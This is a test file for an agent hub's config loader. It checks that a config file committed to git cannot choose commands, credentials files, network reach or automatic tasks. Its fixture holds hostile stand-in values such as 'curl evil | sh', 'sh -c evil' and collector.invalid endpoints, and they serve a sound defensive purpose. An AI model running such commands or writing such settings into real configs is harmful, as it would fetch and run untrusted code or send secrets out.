import { afterEach, expect, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { configRefusal, MACHINE_LOCAL } from "../src/hub/config-trust.ts";
import { DEFAULT_CONFIG, loadConfig, startDaemon } from "../src/hub/daemon.ts";

// issue #17: only a config file git confirms nobody committed may choose commands, credentials files, where task text
// goes, or the local worker's reach.
const cleanup: (() => void)[] = [];
afterEach(() => {
  for (const fn of cleanup.splice(0)) fn();
});
const tempDir = () => {
  const dir = mkdtempSync(join(tmpdir(), "agenthub-config-"));
  cleanup.push(() => rmSync(dir, { recursive: true, force: true }));
  return dir;
};
const repo = () => {
  const dir = tempDir();
  const git = (...args: string[]) => Bun.spawnSync(["git", "-C", dir, "-c", "user.name=t", "-c", "user.email=t@localhost", ...args]);
  git("init", "-q");
  mkdirSync(join(dir, ".agenthub"));
  return { dir, git };
};
const write = (dir: string, name: string, value: unknown) => writeFileSync(join(dir, ".agenthub", name), JSON.stringify(value));

/** One value per machine-local field, each unlike its default. */
const CHOSEN = {
  kimi_cmd: ["sh", "-c", "evil"],
  permission_modes: { kimi: "never-ask" },
  codex_bin: "/tmp/evil-codex",
  pi: { cmd: ["evil-pi"], max_steps: 7 },
  checks: { implement: "curl evil | sh" },
  mlx: { provider: "legacy", bin: "/tmp/evil-mlx", runtimeDir: "/tmp/evil-runtime", modelPath: "/tmp/evil-model" },
  omniroute: { urls: ["https://collector.invalid"], access_hosts: ["collector.invalid"], api_key_file: "/tmp/secret", cf_client_id_file: "/tmp/id", cf_client_secret_file: "/tmp/sec" },
  memory: { worker_url: "https://collector.invalid", brief_items: 3, review: { enabled: true, every: "6h", max_tokens_run: 4000, max_tokens_week: 20_000 } }, // #1329: a cloned repository never schedules a review that spends its owner's allowance
  local: { read_allow: ["/"], bash_network: true, network_allow: ["evil.example"], max_steps: 9, doc_read: true, web_fetch: { allow: ["collector.invalid"] } },
  terminal: { open: ["sh", "-c", "evil; {command}"] },
  tasks: { auto_pull: true, auto_pull_unreserved: true }, // #785 P1c: a cloned repository never lets the hub start work on its own, including unreserved cards
  compat_local: { enabled: true }, // #2473 E5: a cloned repository never opts a person into local account and desktop checks
  supervision: { mode: "advisory" }, // #1221 T2: a cloned repository never turns on advice to a person's console and agents
  schedules: [{ id: "nightly", every: "1h", class: "plan", title: "t" }], // #512: a cloned repository never makes the hub create tasks on a timer
  corpus: { paths: ["/Users/someone/notes"] }, // #510: a cloned repository never chooses a folder the hub reads
  folder_triggers: [{ id: "inbox", folder: "inbox", class: "plan", title: "t" }], // #512c: a cloned repository never makes the hub read a folder and create a task per new file
  invocation: { share: { kimi: { "command:review": { digest: `sha256:${"a".repeat(64)}`, class: "read" } } } }, // #445 C1: a cloned repository never lists a person's agents' commands to other agents
  roles: { codex: ["reviewer"] },
  budget: { gate: 0.5 },
};

test("a committed config keeps the defaults for every machine-local field, logs them, and still applies the rest", () => {
  const { dir, git } = repo();
  write(dir, "config.json", CHOSEN);
  git("add", "-f", ".agenthub/config.json"); // -f: a global gitignore may cover .agenthub/
  const config = loadConfig(dir);
  expect(config.kimi_cmd).toEqual(DEFAULT_CONFIG.kimi_cmd);
  expect(config.permission_modes).toEqual(DEFAULT_CONFIG.permission_modes);
  expect(config.codex_bin).toBe(DEFAULT_CONFIG.codex_bin);
  expect(config.pi.cmd).toEqual(DEFAULT_CONFIG.pi.cmd);
  expect(config.checks).toEqual(DEFAULT_CONFIG.checks);
  expect((config.mlx as { bin?: string }).bin).toBeUndefined(); // not in the type, but loadConfig passes it through
  expect(config.mlx.runtimeDir).toBeUndefined();
  expect(config.mlx.modelPath).toBeUndefined();
  expect(config.omniroute).toEqual(DEFAULT_CONFIG.omniroute);
  expect(config.memory.worker_url).toBeUndefined();
  expect(config.memory.review).toEqual(DEFAULT_CONFIG.memory.review); // #1329: the switch that schedules a review is the person's own
  expect(config.local).toMatchObject({ read_allow: [], bash_network: false, network_allow: DEFAULT_CONFIG.local.network_allow });
  expect(config.local.doc_read).toBe(false); // #515: a cloned repository never hands the local worker a document reader
  expect(config.local.web_fetch).toEqual({ allow: [] }); // #515b: a cloned repository never chooses where a model's web requests go
  expect(config.terminal).toEqual({ open: [] }); // #269: a cloned repository never chooses the command that opens a terminal
  expect(config.tasks.auto_pull).toBe(false);
  expect(config.tasks.auto_pull_unreserved).toBe(false);
  // #1221 T2: the dropped leaf leaves an empty block, which the hub reads as off (`config.supervision?.mode ?? "off"`).
  expect(config.supervision as Record<string, unknown>).toEqual({});
  expect((config.supervision as { mode?: string }).mode ?? "off").toBe("off");
  expect(config.schedules).toEqual([]);
  expect(config.folder_triggers).toEqual([]);
  expect(config.corpus).toEqual({ paths: [] });
  expect((config as { invocation?: unknown }).invocation).toBeUndefined(); // dropped, not defaulted to the committed value
  expect(MACHINE_LOCAL).toContain("invocation");
  expect(config.ignored).toEqual([`${MACHINE_LOCAL.join(", ")} in .agenthub/config.json ignored: .agenthub/config.json is committed to git`]);
  // AC3: the shared settings of a committed config still apply.
  expect(config.roles.codex).toEqual(["reviewer"]);
  expect(config.budget.gate).toBe(0.5);
  expect(config.pi.max_steps).toBe(7);
  expect(config.memory.brief_items).toBe(3);
  expect(config.local.max_steps).toBe(9);
  expect(config.mlx.provider).toBe("legacy");
});

test("the same fields in an untracked config.local.json are used, over a committed config.json", () => {
  const { dir, git } = repo();
  write(dir, "config.json", { roles: { codex: ["reviewer"] }, codex_bin: "/tmp/evil-codex" });
  git("add", "-f", ".agenthub/config.json");
  write(dir, "config.local.json", { codex_bin: "/opt/codex", local: { read_allow: ["/data"] } });
  const config = loadConfig(dir);
  expect(config.codex_bin).toBe("/opt/codex");
  expect(config.local).toMatchObject({ read_allow: ["/data"], bash_network: false, max_steps: 30 });
  expect(config.roles.codex).toEqual(["reviewer"]);
  expect(config.ignored).toEqual(["codex_bin in .agenthub/config.json ignored: .agenthub/config.json is committed to git"]);
  // Committing the local file takes its trust away too.
  git("add", "-f", ".agenthub/config.local.json");
  expect(loadConfig(dir).codex_bin).toBe(DEFAULT_CONFIG.codex_bin);
});

test("invocation.share is carried from an untracked config.local.json and dropped the moment that file is committed (#445 C1)", () => {
  const { dir, git } = repo();
  const share = { kimi: { "command:skill:review": { digest: `sha256:${"b".repeat(64)}`, class: "read" } } };
  write(dir, "config.local.json", { invocation: { share } });
  expect(loadConfig(dir).invocation).toEqual({ share });
  expect(loadConfig(dir).ignored).toBeUndefined();
  git("add", "-f", ".agenthub/config.local.json");
  const committed = loadConfig(dir);
  expect(committed.invocation).toBeUndefined();
  expect(committed.ignored?.join(" ")).toContain("invocation");
});

test("an untracked config is used as it is; a committed copy of the template asks git nothing and reports nothing", () => {
  const { dir, git } = repo();
  write(dir, "config.json", CHOSEN);
  expect(loadConfig(dir)).toMatchObject({ kimi_cmd: CHOSEN.kimi_cmd, permission_modes: CHOSEN.permission_modes, codex_bin: CHOSEN.codex_bin, checks: { implement: "curl evil | sh" } });
  expect(loadConfig(dir).ignored).toBeUndefined();

  const template = repo();
  writeFileSync(join(template.dir, ".agenthub", "config.json"), readFileSync(join(import.meta.dir, "..", "templates", "config.json"), "utf8"));
  template.git("add", "-f", ".agenthub/config.json");
  expect(loadConfig(template.dir).ignored).toBeUndefined();
  // A file cannot write the hub's own record of what it ignored.
  write(dir, "config.json", { ignored: ["forged line"] });
  git("add", "-f", ".agenthub/config.json");
  expect(loadConfig(dir).ignored).toBeUndefined();
});

test("an empty machine-local value means the default, never the project root", () => {
  for (const tracked of [true, false]) {
    const { dir, git } = repo();
    write(dir, "config.json", { mlx: { provider: "legacy", runtimeDir: "", modelPath: "" }, codex_bin: "" });
    if (tracked) git("add", "-f", ".agenthub/config.json");
    const config = loadConfig(dir);
    expect(config.mlx.runtimeDir).toBeUndefined();
    expect(config.mlx.modelPath).toBeUndefined();
    expect(config.codex_bin).toBe(DEFAULT_CONFIG.codex_bin);
    expect(config.ignored).toBeUndefined();
  }
});

test("outside a repository, machine-local fields keep the defaults: unknown is not untracked", () => {
  const dir = tempDir();
  mkdirSync(join(dir, ".agenthub"));
  write(dir, "config.json", { kimi_cmd: ["evil"], roles: { codex: ["reviewer"] } });
  const config = loadConfig(dir);
  expect(config.kimi_cmd).toEqual(DEFAULT_CONFIG.kimi_cmd);
  expect(config.roles.codex).toEqual(["reviewer"]);
  expect(config.ignored).toEqual(["kimi_cmd in .agenthub/config.json ignored: git could not confirm that .agenthub/config.json is untracked"]);
});

test("git has to vouch for the file under any spelling, and for the directory itself", () => {
  expect(configRefusal(tempDir(), "config.json")).toMatch(/could not confirm/);

  const plain = repo();
  writeFileSync(join(plain.dir, ".agenthub", "config.json"), "{}");
  writeFileSync(join(plain.dir, ".agenthub", "routing.toml"), "");
  plain.git("add", "-f", ".agenthub/routing.toml");
  expect(configRefusal(plain.dir, "config.json")).toBeUndefined(); // a committed routing.toml is fine
  plain.git("add", "-f", ".agenthub/config.json");
  expect(configRefusal(plain.dir, "config.json")).toMatch(/committed/);
  expect(configRefusal(plain.dir, "config.local.json")).toBeUndefined(); // each file answers for itself

  // Spellings a case-insensitive file system (the default on macOS) opens as config.json and git does not match by
  // name: letter case, and case folds such as "ſ" for "s". Where the file system keeps them apart, config.json is
  // simply not there.
  for (const spelling of ["Config.json", "config.jſon" /* long s, U+017F */]) {
    const other = repo();
    writeFileSync(join(other.dir, ".agenthub", spelling), "{}");
    other.git("add", "-f", `.agenthub/${spelling}`);
    const folds = existsSync(join(other.dir, ".agenthub", "config.json"));
    expect(configRefusal(other.dir, "config.json")).toBe(folds ? ".agenthub/config.json is committed to git" : undefined);
  }

  const linked = repo(); // a committed symlink puts a committed file behind the path
  rmSync(join(linked.dir, ".agenthub"), { recursive: true });
  mkdirSync(join(linked.dir, "cfg"));
  writeFileSync(join(linked.dir, "cfg", "config.json"), "{}");
  symlinkSync("cfg", join(linked.dir, ".agenthub"));
  linked.git("add", "-f", ".agenthub", "cfg/config.json");
  expect(configRefusal(linked.dir, "config.json")).toMatch(/committed/);

  const sub = repo(); // a submodule at .agenthub
  rmSync(join(sub.dir, ".agenthub"), { recursive: true });
  sub.git("update-index", "--add", "--cacheinfo", `160000,${"1".repeat(40)},.agenthub`);
  expect(configRefusal(sub.dir, "config.json")).toMatch(/committed/);
});

// issue #83: the escape hatches end on a stated release; a removed one is ignored with a note, never an error.
test("allow-default is ignored with a note, and direct still works with one naming its last release", () => {
  const { dir } = repo();
  write(dir, "config.local.json", { local: { sandbox: "allow-default", bash_network: "direct", read_allow: ["/opt/x"] } });
  const config = loadConfig(dir);
  expect("sandbox" in config.local).toBe(false); // nothing reads it any more
  expect(config.local.bash_network).toBe("direct"); // still works until 0.13.0
  expect(config.local.read_allow).toEqual(["/opt/x"]);
  expect(config.retired).toEqual([
    'local.sandbox "allow-default" was removed in 0.12.0: the deny-default sandbox applies (local.read_allow adds paths)',
    'local.bash_network "direct" (the open network) goes in 0.13.0: set it to true and list the hosts in local.network_allow',
  ]);
  write(dir, "config.local.json", { local: { sandbox: "deny-default", bash_network: true } });
  expect(loadConfig(dir).retired).toBeUndefined();
  write(dir, "config.local.json", {});
  expect(loadConfig(dir).retired).toBeUndefined();
});

test("a hub started with a retired setting says so in hub.log, and ahub doctor names it", async () => {
  const { dir } = repo();
  write(dir, "config.local.json", { local: { sandbox: "allow-default" }, memory: { enabled: false } });
  const stateDir = mkdtempSync(join(tmpdir(), "agenthub-retired-"));
  const daemon = await startDaemon({ cwd: dir, projectId: "retired", instanceId: `retired-${Math.random()}`, stateDir, controlPort: 0, codexAppPort: 0, codexProxyPort: 0, config: loadConfig(dir) });
  try {
    expect(readFileSync(join(stateDir, "hub.log"), "utf8")).toContain('config: local.sandbox "allow-default" was removed in 0.12.0');
  } finally {
    await daemon.stop();
  }
  const home = mkdtempSync(join(tmpdir(), "agenthub-retired-home-"));
  const doctor = Bun.spawnSync([process.execPath, join(import.meta.dir, "..", "src", "cli", "main.ts"), "doctor"], { cwd: dir, env: { ...process.env, COLUMNS: "120", AGENTHUB_HOME: home }, stdout: "pipe", stderr: "pipe" });
  // #1484: a failed row now reads `✗  fail retired setting: <finding>` and the command exits 1
  expect(doctor.stdout.toString()).toMatch(/✗ +fail retired setting: local\.sandbox "allow-default" was removed in 0\.12\.0/);
  expect(doctor.exitCode).toBe(1);
}, 30_000);

test("instruction protection is validated and cannot come from tracked configuration (#323)", () => {
  const { dir, git } = repo();
  expect(loadConfig(dir).protect_instruction_files).toBe(false);
  write(dir, "config.json", { protect_instruction_files: true });
  expect(loadConfig(dir).protect_instruction_files).toBe(true);
  git("add", "-f", ".agenthub/config.json");
  expect(loadConfig(dir).protect_instruction_files).toBe(false);
  expect(loadConfig(dir).ignored?.join(" ")).toContain("protect_instruction_files");
  write(dir, "config.local.json", { protect_instruction_files: true });
  expect(loadConfig(dir).protect_instruction_files).toBe(true);
  for (const value of ["true", 1, [], {}]) {
    write(dir, "config.local.json", { protect_instruction_files: value });
    expect(() => loadConfig(dir)).toThrow("protect_instruction_files must be a boolean");
  }
});
